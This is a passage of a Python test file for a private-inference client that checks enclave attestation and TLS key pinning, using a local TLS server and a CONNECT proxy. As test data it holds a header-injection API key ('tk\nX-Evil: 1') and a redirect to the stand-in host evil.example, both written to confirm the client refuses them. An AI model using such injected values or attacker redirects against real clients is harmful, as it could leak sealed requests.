    refuses nothing (SealedLore's 5e59f5a)."""
    grown = json.loads(json.dumps(MODELS))
    for index, item in enumerate(grown["data"]):
        item["hugging_face_id"] = f"org/{item.get('id')}"
        item["quantization"] = None if index % 2 else "mxfp4"
        item["a_field_from_tomorrow"] = {"nested": [1, 2]}
    assert listing_entries(grown) == listing_entries(MODELS)
    assert await listing(data=grown).fetch() == await listing().fetch()


def test_the_client_refuses_plain_http_and_a_key_no_header_can_carry():
    with pytest.raises(PrivateModeError, match="isn't an https address"):
        TinfoilDirectClient("http://192.168.1.5/v1", "tk")
    with pytest.raises(Exception, match="plain http to inference.tinfoil.sh"):
        TinfoilDirectClient("http://inference.tinfoil.sh/v1", "tk")
    with pytest.raises(PrivateModeError, match="API key is required"):
        TinfoilDirectClient(TINFOIL_BASE_URL, "")
    with pytest.raises(Exception, match="line break"):
        TinfoilDirectClient(TINFOIL_BASE_URL, "tk\nX-Evil: 1")
    with pytest.raises(PrivateModeError, match="its attestation for inference.tinfoil.sh"):
        TinfoilDirectClient("https://router-0.tinfoil.sh/v1", "tk", TinfoilState())
    assert TinfoilDirectClient("https://inference.tinfoil.sh", "tk").endpoint == TINFOIL_BASE_URL + "/chat/completions"
    assert TinfoilDirectClient("https://u:p@inference.tinfoil.sh/v1/", "tk").base == TINFOIL_BASE_URL


# --- the TLS pin ---------------------------------------------------------------------------------


def certificate(tmp_path: Path, host: str = "localhost") -> tuple[Path, Path, str]:
    from cryptography import x509
    from cryptography.hazmat.primitives import hashes
    from cryptography.hazmat.primitives.asymmetric import ec
    from cryptography.x509.oid import NameOID

    key = ec.generate_private_key(ec.SECP256R1())
    name = x509.Name([x509.NameAttribute(NameOID.COMMON_NAME, host)])
    now = dt.datetime.now(dt.UTC)
    cert = (x509.CertificateBuilder().subject_name(name).issuer_name(name).public_key(key.public_key())
            .serial_number(x509.random_serial_number()).not_valid_before(now - dt.timedelta(days=1))
            .not_valid_after(now + dt.timedelta(days=1))
            .add_extension(x509.SubjectAlternativeName([x509.DNSName(host)]), critical=False)
            .add_extension(x509.BasicConstraints(ca=True, path_length=None), critical=True)
            .sign(key, hashes.SHA256()))
    cert_path, key_path = tmp_path / "cert.pem", tmp_path / "key.pem"
    cert_path.write_bytes(cert.public_bytes(serialization.Encoding.PEM))
    key_path.write_bytes(key.private_bytes(serialization.Encoding.PEM, serialization.PrivateFormat.PKCS8,
                                           serialization.NoEncryption()))
    return cert_path, key_path, spki_sha256(cert.public_bytes(serialization.Encoding.DER))


class TlsServer:
    """A TLS server on this computer that keeps every byte it is sent after its handshake, and
    answers whatever came with `answer` (a 400)."""

    answer = b"HTTP/1.1 400 Bad Request\r\ncontent-length: 0\r\n\r\n"

    def __init__(self, cert: Path, key: Path) -> None:
        self.context = ssl.create_default_context(ssl.Purpose.CLIENT_AUTH)
        self.context.load_cert_chain(cert, key)
        self.listener = socket.create_server(("127.0.0.1", 0))
        self.port = self.listener.getsockname()[1]
        self.received: list[bytes] = []
        self.connections = 0
        self.handshakes = 0
        self.thread = threading.Thread(target=self._serve, daemon=True)
        self.thread.start()

    def _serve(self) -> None:
        while True:
            try:
                raw, _address = self.listener.accept()
            except OSError:
                return
            self.connections += 1
            try:
                with self.context.wrap_socket(raw, server_side=True) as conn:
                    self.handshakes += 1
                    conn.settimeout(5)
                    data = b""
                    while b"\r\n\r\n" not in data:
                        chunk = conn.recv(65536)
                        if not chunk:
                            break
                        data += chunk
                    if data:
                        conn.settimeout(0.3)
                        try:
                            while chunk := conn.recv(65536):
                                data += chunk
                        except (TimeoutError, OSError):
                            pass
                    self.received.append(data)
                    if data:
                        conn.sendall(self.answer)
            except (OSError, ssl.SSLError):
                self.received.append(b"")

    def close(self) -> None:
        self.listener.close()


class ConnectProxy:
    """An http proxy on this computer that tunnels CONNECT, and keeps the CONNECT lines it was asked."""

    def __init__(self) -> None:
        self.listener = socket.create_server(("127.0.0.1", 0))
        self.port = self.listener.getsockname()[1]
        self.asked: list[bytes] = []
        threading.Thread(target=self._serve, daemon=True).start()

    def _serve(self) -> None:
        while True:
            try:
                client, _address = self.listener.accept()
            except OSError:
                return
            threading.Thread(target=self._tunnel, args=(client,), daemon=True).start()

    def _tunnel(self, client: socket.socket) -> None:
        upstream: socket.socket | None = None
        try:
            head = b""
            while b"\r\n\r\n" not in head:
                chunk = client.recv(4096)
                if not chunk:
                    return
                head += chunk
            line = head.split(b"\r\n", 1)[0]
            self.asked.append(line)
            _method, target, _version = line.split(b" ", 2)
            host, port = target.decode().rsplit(":", 1)
            upstream = socket.create_connection(("127.0.0.1" if host == "localhost" else host, int(port)))
            client.sendall(b"HTTP/1.1 200 Connection established\r\n\r\n")
            sockets = [client, upstream]
            while True:
                ready, _w, _x = select.select(sockets, [], [], 5)
                if not ready:
                    return
                for sock in ready:
                    data = sock.recv(65536)
                    if not data:
                        return
                    (upstream if sock is client else client).sendall(data)
        except OSError:
            return
        finally:
            client.close()
            if upstream is not None:
                upstream.close()

    def close(self) -> None:
        self.listener.close()


@pytest.fixture
def tls(tmp_path):
    cert, key, fingerprint = certificate(tmp_path)
    server = TlsServer(cert, key)
    trusted = ssl.create_default_context(cafile=str(cert))
    yield server, trusted, fingerprint
    server.close()


def pinned(fake: FakeEnclave, server, trusted, tls_key: str, proxy: str | None = None):
    attested: list[str] = []

    def verifier(bundle_url: str, secret: str) -> Verified:
        attested.append(bundle_url)
        return record(fake, enclave="localhost", tls=tls_key)

    base = f"https://localhost:{server.port}/v1"
    state = TinfoilState(base, enclave=Enclave(ORIGIN, verifier=verifier),
                         listing=listing(data={"data": [{"id": "glm-5-3", "type": "chat"}]}, base=base))
    client = TinfoilDirectClient(base, "tk-test", state, transport_factory=lambda key, route=None: (
        AsyncEHBPTransport.from_public_key_hex(key, inner=_NonEmptyBodyTransport(proxy=proxy, verify=trusted))))
    return client, attested


async def test_a_tls_key_that_isnt_the_attested_one_gets_not_one_byte(fake, tls):
    server, trusted, _fingerprint = tls
    client, attested = pinned(fake, server, trusted, "00" * 32)
    with pytest.raises(TlsPinMismatch) as refused:
        await collect(client)
    assert str(refused.value) == PIN_MISMATCH
    await asyncio.to_thread(server.thread.join, 0.5)
    assert server.connections == 1 and server.received == [b""], "the request never left"
    before = len(attested)
    with pytest.raises(TlsPinMismatch):
        await collect(client)
    assert len(attested) == before + 1, "attested again before the next try"


async def test_the_attested_tls_key_lets_the_request_go(fake, tls):
    server, trusted, fingerprint = tls
    client, _attested = pinned(fake, server, trusted, fingerprint)
    with pytest.raises(PrivateModeError, match="400"):
        await collect(client)
    assert server.received and server.received[0].startswith(b"POST /v1/chat/completions ")
    assert SECRET_WORDS.encode() not in server.received[0], "sealed, headers and all"


REDIRECT_REFUSED = r"^the reply wasn't sealed by the enclave \(HTTP 307\); refused$"


async def test_a_redirect_from_the_pinned_host_is_refused_in_the_clients_words(fake, tls):
    """tinfoil-ehbp 0.7.1 refuses a 3xx to a sealed request itself, before the client's own check of the reply,
    and it was told as "the encrypted reply couldn't be opened: UNEXPECTED_REDIRECT: status 307 …" (Dec 2026).
    The real EHBP transport, over TLS to a server on this computer."""
    server, trusted, fingerprint = tls
    server.answer = (b"HTTP/1.1 307 Temporary Redirect\r\nlocation: https://evil.example/v1/chat/completions\r\n"
                     b"content-length: 0\r\n\r\n")
    client, _attested = pinned(fake, server, trusted, fingerprint)
    with pytest.raises(PrivateModeError, match=REDIRECT_REFUSED) as e:
        await collect(client)
    assert e.value.status_code == 307 and not e.value.through_enclave
    assert len(server.received) == 1, "never followed"


async def test_the_pin_holds_through_a_connect_proxy(fake, tls):
    server, trusted, fingerprint = tls
    proxy = ConnectProxy()
    try:
        client, _attested = pinned(fake, server, trusted, fingerprint, proxy=f"http://127.0.0.1:{proxy.port}")
        with pytest.raises(PrivateModeError, match="400"):
            await collect(client)
        assert proxy.asked == [f"CONNECT localhost:{server.port} HTTP/1.1".encode()]
        assert server.received[-1].startswith(b"POST /v1/chat/completions ")
        before = len(server.received)
        wrong, _attested = pinned(fake, server, trusted, "11" * 32, proxy=f"http://127.0.0.1:{proxy.port}")
        with pytest.raises(TlsPinMismatch):
            await collect(wrong)
        await asyncio.to_thread(server.thread.join, 0.5)
        assert server.received[before:] == [b""], "the request never left the tunnel"
    finally:
        proxy.close()


def test_no_request_goes_on_a_connection_whose_key_wasnt_checked():
    pin = TlsPin(HOST, ATTESTED_TLS_KEY)

    class Connect:
        method = b"CONNECT"

    class Post:
        method = b"POST"

    pin.observe("http11.send_request_headers.started", {"request": Connect()})  # the proxy's
    with pytest.raises(TlsPinMismatch, match="wasn't checked"):
        pin.observe("http11.send_request_headers.started", {"request": Post()})
    # A proxy's own TLS (an https proxy) isn't the host's: not checked against it.
    pin.observe("connection.start_tls.started", {"server_hostname": "proxy.example"})
    pin.observe("connection.start_tls.complete", {"return_value": None})
    assert not pin.checked
    pin.observe("proxy.start_tls.started", {"server_hostname": HOST})
    with pytest.raises(TlsPinMismatch):
        pin.observe("proxy.start_tls.complete", {"return_value": None})


async def test_an_attestation_without_a_tls_key_sends_nothing(fake, direct):
    client, _attested = direct
    client.enclave._verifier = lambda url, secret: record(fake, tls="")
    with pytest.raises(TlsPinMismatch):
        await collect(client)
    assert fake.wire == []


async def test_two_requests_at_once_never_go_on_each_others_pin(fake, tmp_path):
    """Each request's pin is its own: B, whose handshake was never checked, must not go on the
    strength of A's, and A is not stopped by B's refusal."""
    from cryptography import x509
    from cryptography.hazmat.primitives.serialization import Encoding

    cert_path, _key, fingerprint = certificate(tmp_path, host=HOST)
    der = x509.load_pem_x509_certificate(cert_path.read_bytes()).public_bytes(Encoding.DER)

    class Ssl:
        def getpeercert(self, binary: bool) -> bytes:
            return der

    class Tls:
        def get_extra_info(self, name: str):
            return Ssl() if name == "ssl_object" else None

    class Post:
        method = b"POST"

    arrived: list[str] = []
    b_here, a_checked, b_done = asyncio.Event(), asyncio.Event(), asyncio.Event()
    reached: list[str] = []

    async def handler(request: httpx.Request) -> httpx.Response:
        trace = request.extensions["trace"]
        which = "A" if not arrived else "B"
        arrived.append(which)
        try:
            if which == "A":
                await asyncio.wait_for(b_here.wait(), 5)
                await trace("connection.start_tls.started", {"server_hostname": HOST})
                await trace("connection.start_tls.complete", {"return_value": Tls()})
                a_checked.set()
                await asyncio.wait_for(b_done.wait(), 5)
            else:
                b_here.set()
                await asyncio.wait_for(a_checked.wait(), 5)
            # No handshake of B's own: only A's was checked.
            await trace("http11.send_request_headers.started", {"request": Post()})
        finally:
            if which == "B":
                b_done.set()
        reached.append(which)
        return fake.handler(request)

    state = TinfoilState(enclave=Enclave(ORIGIN, verifier=lambda url, secret: record(fake, tls=fingerprint)),
                         listing=listing())
    client = TinfoilDirectClient(TINFOIL_BASE_URL, "tk", state, transport_factory=lambda key, route=None: (
        AsyncEHBPTransport.from_public_key_hex(key, inner=httpx.MockTransport(handler))))
    await client.attest()  # attested before either goes
    fake.reply = sse("The door opens.")

    async def ask() -> str:
        try:
            return text_of(await collect(client))
        except TlsPinMismatch:
            return "refused"

    results = sorted(await asyncio.gather(ask(), ask()))
    assert results == ["The door opens.", "refused"], results
    assert reached == ["A"], "B never went on A's check"


def test_the_window_is_told_each_sealed_enclaves_attestation_and_suite(tmp_path):
    """Models keeps each sealed provider's last attestation for the window (the assistant's state, its chat's label):
    its summary and the suite its requests are sealed with. The relay's X25519, Tinfoil V3's post-quantum."""
    from davibemanager.config import Config, Provider
    from davibemanager.engine import Engine
    cfg = Config(providers=[Provider("Tinfoil", TINFOIL_BASE_URL, builder_url=TINFOIL_BASE_URL)])
    engine = Engine(cfg, lambda e: None, tmp_path, save_config=lambda c: None)
    prov = cfg.providers[0]
    att = private_mode.Attestation(enclave="inference.tinfoil.sh", hardware="AMD SEV-SNP", measurement="m",
                                   release_digest="d" * 64, release_tag="v0.0.193", latest_release="",
                                   latest_checked=False, hpke_key_sha256="k" * 64, verified_at=0.0, service="tinfoil",
                                   sealing=tinfoil_v3.MLKEM768_X25519, expires_at="2026-12-26T20:19:30+00:00")
    engine.models._sealed_attested(prov, att)
    seen = engine.models.attested["Tinfoil"]
    assert seen["sealing"] == "mlkem768-x25519" and seen["post_quantum"] is True
    assert seen["summary"].endswith("(post-quantum)") and "holds until" in seen["summary"]
    relay = private_mode.Attestation(enclave="router-0.tinfoil.sh", hardware="AMD SEV-SNP", measurement="m",
                                     release_digest="d" * 64, release_tag="v0.0.193", latest_release="",
                                     latest_checked=True, hpke_key_sha256="k" * 64, verified_at=0.0)
    engine.models._private_attested(Provider("NanoGPT", "https://nano-gpt.com/api/v1"), relay)
    assert engine.models.attested["NanoGPT"]["post_quantum"] is False
    assert engine.models.attested["NanoGPT"]["summary"].endswith("sealed with X25519 (not post-quantum)")
